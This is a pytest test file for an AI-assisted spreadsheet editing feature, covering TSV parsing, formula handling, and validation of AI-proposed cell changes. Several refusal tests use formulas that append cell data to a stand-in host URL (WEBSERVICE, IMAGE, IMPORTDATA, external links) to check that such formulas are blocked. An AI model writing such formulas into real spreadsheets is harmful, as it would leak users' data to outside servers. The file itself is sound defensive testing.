import json

import pytest

from parrot.backend.integrations import sheets

SEL = "Month\tSales\r\nJanuary\t77\r\nFebruary\t35\r\nMarch\t56\r\nApril\t112\r\n"


class FakeAI:
    def __init__(self, reply):
        self.reply = reply
        self.calls = []

    def chat(self, model, system, user, max_tokens=2000, timeout=45):
        self.calls.append((model, system, user, max_tokens))
        if isinstance(self.reply, Exception):
            raise self.reply
        return self.reply if isinstance(self.reply, str) else json.dumps(self.reply)


def plan(reply, instruction="do it", sel=SEL, **kw):
    return sheets.plan_sheet_action(instruction, sel, FakeAI(reply), "m", **kw)


# --- detection -------------------------------------------------------------

@pytest.mark.parametrize("proc,title,expected", [
    ("EXCEL.EXE", "Book1 - Excel", True),
    ("chrome.exe", "Budget 2026 - Google Sheets", True),
    ("msedge.exe", "Q3 plan - Google Sheets - Work - Microsoft Edge", True),
    ("soffice.bin", "data.ods - LibreOffice Calc", True),
    ("scalc.exe", "Untitled 1", True),
    ("msedge.exe", "Budget.xlsx - Excel", True),
    ("chrome.exe", "Google Docs", False),
    ("winword.exe", "Report - Word", False),
    ("slack.exe", "general", False),
    ("", "", False),
])
def test_is_spreadsheet(proc, title, expected):
    from parrot.apps import AppContext
    assert sheets.is_spreadsheet(AppContext(process=proc, title=title)) is expected


def test_mac_spreadsheets():
    from parrot.apps import AppContext
    assert sheets.is_spreadsheet(AppContext(process="microsoft excel", bundle_id="com.microsoft.Excel"))
    assert sheets.is_excel(AppContext(process="microsoft excel", bundle_id="com.microsoft.Excel"))
    assert sheets.is_spreadsheet(AppContext(process="numbers", bundle_id="com.apple.iWork.Numbers"))
    assert sheets.is_spreadsheet(AppContext(process="safari", title="Budget - Google Sheets", bundle_id="com.apple.Safari"))


# --- TSV -------------------------------------------------------------------

def test_parse_excel_clipboard_with_trailing_crlf():
    assert sheets.parse_tsv(SEL) == [["Month", "Sales"], ["January", "77"], ["February", "35"],
                                     ["March", "56"], ["April", "112"]]


def test_parse_lf_and_no_trailing_newline_and_empty_cells():
    assert sheets.parse_tsv("a\t\tc\nd\te\tf") == [["a", "", "c"], ["d", "e", "f"]]
    assert sheets.parse_tsv("\r\n") == [[""]]           # one empty cell copied
    assert sheets.parse_tsv("") == []


def test_parse_quoted_cells():
    text = 'name\tnote\r\n"Smith, J"\t"line1\nline2"\r\nx\t"has ""quotes"" and\ttab"\r\n'
    assert sheets.parse_tsv(text) == [["name", "note"], ["Smith, J", "line1\nline2"],
                                      ["x", 'has "quotes" and\ttab']]


def test_unquoted_quote_inside_cell_is_literal():
    assert sheets.parse_tsv('5" pipe\t=IF(A1>1,"y","n")') == [['5" pipe', '=IF(A1>1,"y","n")']]


@pytest.mark.parametrize("rows", [
    [["a", "b"], ["c", "d"]],
    [["tab\there", "new\nline"], ['"starts with quote', 'mid "quote"']],
    [["", ""], ["", "x"]],
    [["=B2*C2", "=SUM(B2:B5)"]],
    [["lf\ninside", "ünïcödé ✓"]],
])
def test_round_trip(rows):
    assert sheets.parse_tsv(sheets.to_tsv(rows)) == rows
    assert sheets.parse_tsv(sheets.to_tsv(rows, trailing_newline=True)) == rows


def test_crlf_inside_a_cell_becomes_lf():
    assert sheets.parse_tsv(sheets.to_tsv([["a\r\nb"]])) == [["a\nb"]]


def test_to_tsv_uses_crlf_and_quotes_only_when_needed():
    assert sheets.to_tsv([["a", "b"], ["c", 'd"e']]) == 'a\tb\r\nc\td"e'
    assert sheets.to_tsv([["x\ty"]]) == '"x\ty"'
    assert sheets.to_tsv([["a"]], trailing_newline=True) == "a\r\n"


# --- helpers -----------------------------------------------------------------

def test_column_letters_and_anchor():
    assert [sheets.idx_to_col(i) for i in (0, 25, 26, 51, 701, 702)] == ["A", "Z", "AA", "AZ", "ZZ", "AAA"]
    assert all(sheets.col_to_idx(sheets.idx_to_col(i)) == i for i in range(1000))
    assert sheets.parse_anchor("C5") == (4, 2)
    assert sheets.parse_anchor("$b$2") == (1, 1)
    assert sheets.parse_anchor("5C") is None and sheets.parse_anchor(None) is None
    assert sheets.anchor_from_instruction("add a total row, my table starts at A1") == "A1"
    assert sheets.anchor_from_instruction("the data begins in cell d3 so sum it") == "D3"
    assert sheets.anchor_from_instruction("sum column B at the bottom") is None


def test_shift_formula_skips_strings_and_function_names():
    assert sheets.shift_formula("=B2*C2", 4, 2) == "=D6*E6"
    assert sheets.shift_formula('=SUM(B2:B5)&"A1"', 1, 0) == '=SUM(B3:B6)&"A1"'
    assert sheets.shift_formula("=LOG10(A1)+$A$1", 0, 1) == "=LOG10(B1)+$B$1"


def test_evaluator():
    rows = [["Item", "Qty", "Price", "Line"],
            ["a", "2", "$1,000.50", "=B2*C2"],
            ["b", "3", "10%", "=ROUND(B3/C3, 1)"],
            ["Total", "=SUM(B2:B3)", "=AVERAGE(B2:B3)", "=SUM(D2:D3)-2^2+(-1)"],
            ["n", "=COUNT(A1:C3)", "=MAX(B2:B3)*MIN(B2,B3)", "=ABS(-4)+PRODUCT(B2:B3)"]]
    out = sheets.resolve_formulas(rows)
    assert out[1][3] == "2001"
    assert out[2][3] == "30"
    assert out[3] == ["Total", "5", "2.5", str(2001 + 30 - 4 - 1)]
    assert out[4][1:] == ["4", "6", "10"]


def test_evaluator_errors():
    for bad in (["=A1"], ["=1/0"], ["=VLOOKUP(1,A1:A2,1)"], ["=A1+", "x"], ["=B1", "text+1"]):
        rows = [bad + [""] * (2 - len(bad))]
        if bad == ["=B1", "text+1"]:
            rows = [["=B1+1", "hello"]]
        with pytest.raises(sheets.FormulaError):
            sheets.resolve_formulas(rows)


def test_anchor_mode_keeps_formulas_but_freezes_random():
    rows = [["Sales", "Rand"], ["5", "=RANDBETWEEN(1,1)"], ["=SUM(A2:A2)", "=A2*B2"], ["=VLOOKUP(1,A1:A2,1)", ""]]
    out = sheets.resolve_formulas(rows, (0, 0))
    assert out == [["Sales", "Rand"], ["5", "1"], ["=SUM(A2:A2)", "=A2*B2"], ["=VLOOKUP(1,A1:A2,1)", ""]]
    out = sheets.resolve_formulas(rows[:3], (9, 3))
    assert out[2] == ["=SUM(D11:D11)", "=D11*E11"]


# --- planning ---------------------------------------------------------------

def test_empty_selection():
    for sel in ("", None):
        p = plan({"rows": [["x"]]}, sel=sel)
        assert not p.ok and p.error == "Select the cells first"


def test_good_plan_computes_values_in_code():
    reply = {"rows": [["Month", "Sales", "Random", "Total"],
                      ["January", "77", "42", "=B2*C2"],
                      ["February", "35", "19", "=B3*C3"],
                      ["March", "56", "63", "=B4*C4"],
                      ["April", "112", "28", "=B5*C5"]],
             "summary": "Added columns C (Random) and D (Total) with formulas"}
    p = plan(reply)
    assert p.ok and not p.formulas and p.error == ""
    assert p.summary == "Added columns C (Random) and D (Total)"
    assert [r[3] for r in p.rows] == ["Total", "3234", "665", "3528", "3136"]


def test_plan_prompt_contains_block_and_budget():
    ai = FakeAI({"rows": [["a"]], "summary": "s"})
    sheets.plan_sheet_action("sum column B", SEL, ai, "cmd-model")
    model, system, user, max_tokens = ai.calls[0]
    assert model == "cmd-model" and "block coordinates" in system.lower()
    assert '["April", "112"]' in user and "sum column B" in user and max_tokens >= 800


def test_plan_with_anchor_keeps_formulas():
    reply = {"rows": [["Month", "Sales"], ["Jan", "1"], ["Total", "=SUM(B2:B2)"]], "summary": "Added a total row"}
    p = plan(reply, sel="Month\tSales\r\nJan\t1\r\n", anchor="C3")
    assert p.ok and p.formulas and p.rows[2] == ["Total", "=SUM(D4:D4)"]
    p = plan(reply, instruction="add a total, my table starts at A1", sel="Month\tSales\r\nJan\t1\r\n")
    assert p.ok and p.rows[2] == ["Total", "=SUM(B2:B2)"]


def test_non_rectangular_and_non_string_cells_are_repaired():
    reply = '```json\n{"rows": [["Month", "Sales", "X"], ["January", 77], ["February", 35.0, null, true]], "summary": "s"}\n```'
    p = plan(reply, sel="Month\tSales\r\nJanuary\t77\r\nFebruary\t35\r\n")
    assert p.ok
    assert p.rows == [["Month", "Sales", "X", ""], ["January", "77", "", ""], ["February", "35", "", "TRUE"]]


def test_shrinking_block_is_padded_to_clear_old_cells():
    p = plan({"rows": [["Month"], ["April"]], "summary": "Kept one"})
    assert p.ok and len(p.rows) == 5 and all(len(r) == 2 for r in p.rows)
    assert p.rows[2:] == [["", ""]] * 3


def test_bare_list_reply_is_accepted():
    p = plan('[["a", "b"], ["c", "d"]]', sel="a\tb\r\n")
    assert p.ok and p.rows == [["a", "b"], ["c", "d"]] and p.summary


@pytest.mark.parametrize("reply,msg", [
    ("sorry, I can't do that", "isn't a table"),
    ("{not json at all", "isn't a table"),
    ({"rows": []}, "didn't return"),
    ({"summary": "no rows key"}, "didn't return"),
    ({"rows": "a,b"}, "didn't return"),
    ({"rows": [], "error": "Nothing to sort"}, "Nothing to sort"),
    ({"rows": [["1"]] * 501}, "too large"),
    ({"rows": [["1"] * 51]}, "too large"),
    ({"rows": [["=1/0"]]}, "Couldn't compute"),
    ({"rows": [["=VLOOKUP(1,A1:A2,1)"]]}, "Couldn't compute"),
])
def test_bad_replies_fail_gracefully(reply, msg):
    p = plan(reply, sel="x\r\n")
    assert not p.ok and msg in p.error and p.rows == []


def test_ai_exception_and_huge_selection_never_raise():
    p = plan(RuntimeError("Can't reach the AI service"))
    assert not p.ok and "reach" in p.error
    huge = "\r\n".join(["1"] * 600)
    p = plan({"rows": [["1"]]}, sel=huge)
    assert not p.ok and "too large" in p.error
    p = plan({"rows": [["1"]]}, instruction="   ")
    assert not p.ok


# ------------------------------------------------------------ big sheets: changes only
class _FakeAI:
    def __init__(self, reply):
        self.reply, self.user = reply, None

    def chat(self, model, system, user, **k):
        self.user = user
        return self.reply


def _block(n_rows=108):
    rows = [["Qty", "x", "Price", "y", "z"]] + [[str(i), "0", str(i * 2), "0", "0"] for i in range(1, n_rows)]
    return sheets.to_tsv(rows)


def test_changes_plan_writes_only_the_new_column():
    ai = _FakeAI('{"changes": [{"cell": "F1", "value": "Product"}, {"fill": "F2:F108", "formula": "=A2*C2"}],'
                 ' "summary": "Added Product in column F"}')
    plan = sheets.plan_sheet_changes("multiply A and C into F", _block(), ai, "m", anchor="A1")
    assert plan.ok and len(plan.patches) == 1
    p = plan.patches[0]
    assert p.address == "F1:F108"
    assert p.rows[0] == ["Product"] and p.rows[1] == ["=A2*C2"] and p.rows[-1] == ["=A108*C108"]
    assert '"row": "..."' in ai.user and '"row": 108' in ai.user       # big block sent as a sample


def test_changes_follow_the_block_position_on_the_sheet():
    ai = _FakeAI('{"changes": [{"fill": "C2:C3", "formula": "=A2*$B$1"}], "summary": "x"}')
    plan = sheets.plan_sheet_changes("x", _block(5), ai, "m", anchor="D10")    # block starts at D10
    assert plan.patches[0].address == "F11:F12"
    assert plan.patches[0].rows == [["=D11*$E$10"], ["=D12*$E$10"]]


def test_fill_formula_keeps_absolute_references():
    assert sheets.fill_formula("=A2*$C$1+B$1", 3, 0) == "=A5*$C$1+B$1"
    assert sheets.fill_formula('=A2&"B2"', 1, 1) == '=B3&"B2"'


def test_unsafe_formulas_are_refused():
    ai = _FakeAI('{"changes": [{"cell": "F1", "value": "=WEBSERVICE(\\"http://x\\")"}], "summary": "x"}')
    plan = sheets.plan_sheet_changes("x", _block(), ai, "m", anchor="A1")
    assert not plan.ok and "isn't allowed" in plan.error


def test_needs_full_is_reported_for_sorting():
    ai = _FakeAI('{"changes": [], "error": "needs_full"}')
    assert sheets.plan_sheet_changes("sort by price", _block(), ai, "m", anchor="A1").error == "needs_full"


@pytest.mark.parametrize("said, expect", [
    ("I have a data from column A to column E. I want to see the multiplication of column A and C", True),
    ("So, there are some numbers here on the spreadsheet from column A. I want the multiplications", True),
    ("Add a total row at the bottom", True),
    ("Total revenue", False),                                          # a cell entry
    ("Q3 revenue grew twelve percent over last year", False),         # "Q3" is not a column
    ("The table is booked for dinner at eight tonight", False),
])
def test_looks_like_request(said, expect):
    assert sheets.looks_like_request(said) is expect


def test_label_and_formula_on_one_cell_never_lose_the_formula():
    ch = [{"cell": "A109", "value": "Total"}, {"cell": "A109", "value": "=SUM(A2:A108)"},
          {"cell": "B109", "value": "=SUM(B2:B108)"}]
    patches, err = sheets.changes_to_patches(ch, (0, 0), block_cols=11)
    assert not err
    assert [(p.address, p.rows) for p in patches] == [("A109:B109", [["=SUM(A2:A108)", "=SUM(B2:B108)"]]),
                                                      ("L109", [["Total"]])]


def test_small_selection_with_known_position_allows_any_function():
    ai = _FakeAI('{"rows": [["A", "B"], ["1", "=IF(A2>0,\\"y\\",\\"n\\")"]], "summary": "x"}')
    plan = sheets.plan_sheet_action("flag positives", "A\tB\r\n1\t", ai, "m", anchor="A1")
    assert plan.ok and plan.rows[1][1] == '=IF(A2>0,"y","n")'


def test_small_selection_refuses_unsafe_formulas():
    ai = _FakeAI('{"rows": [["A"], ["=WEBSERVICE(\\"http://x\\")"]], "summary": "x"}')
    assert not sheets.plan_sheet_action("x", "A\r\n1", ai, "m", anchor="A1").ok


def test_a_quarter_or_a_half_year_is_not_a_cell_address():
    assert sheets.anchor_from_instruction("add a total for revenue that is in Q4") is None
    assert sheets.anchor_from_instruction("sum the column which is in H1 of this year") is None
    assert sheets.anchor_from_instruction("my table starts at B2") == "B2"
    assert sheets.anchor_from_instruction("the table is at c5, add a total") == "C5"


@pytest.mark.parametrize("cell", [
    '=WEBSERVICE("https://x.test/?"&A2)', '+WEBSERVICE("https://x.test/?"&A2)', '@HYPERLINK("http://x.test")',
    '-IMPORTDATA("x")', '=IMAGE("https://x.test/?d="&A2)', "='\\\\host\\share\\[b.xlsx]S'!A1", "=[budget.xlsx]Sheet1!A1"])
def test_formulas_that_leave_the_workbook_are_refused_however_they_start(cell):
    assert sheets._reaches_outside(cell)


@pytest.mark.parametrize("cell", ["=SUM(A1:A3)", "-5", "+1 555 0100", "@ravi", "=Table1[Sales]*2", "Total",
                                  "see https://example.com", "=IF(A1>0,\"yes\",\"no\")"])
def test_ordinary_cells_are_written(cell):
    assert not sheets._reaches_outside(cell)
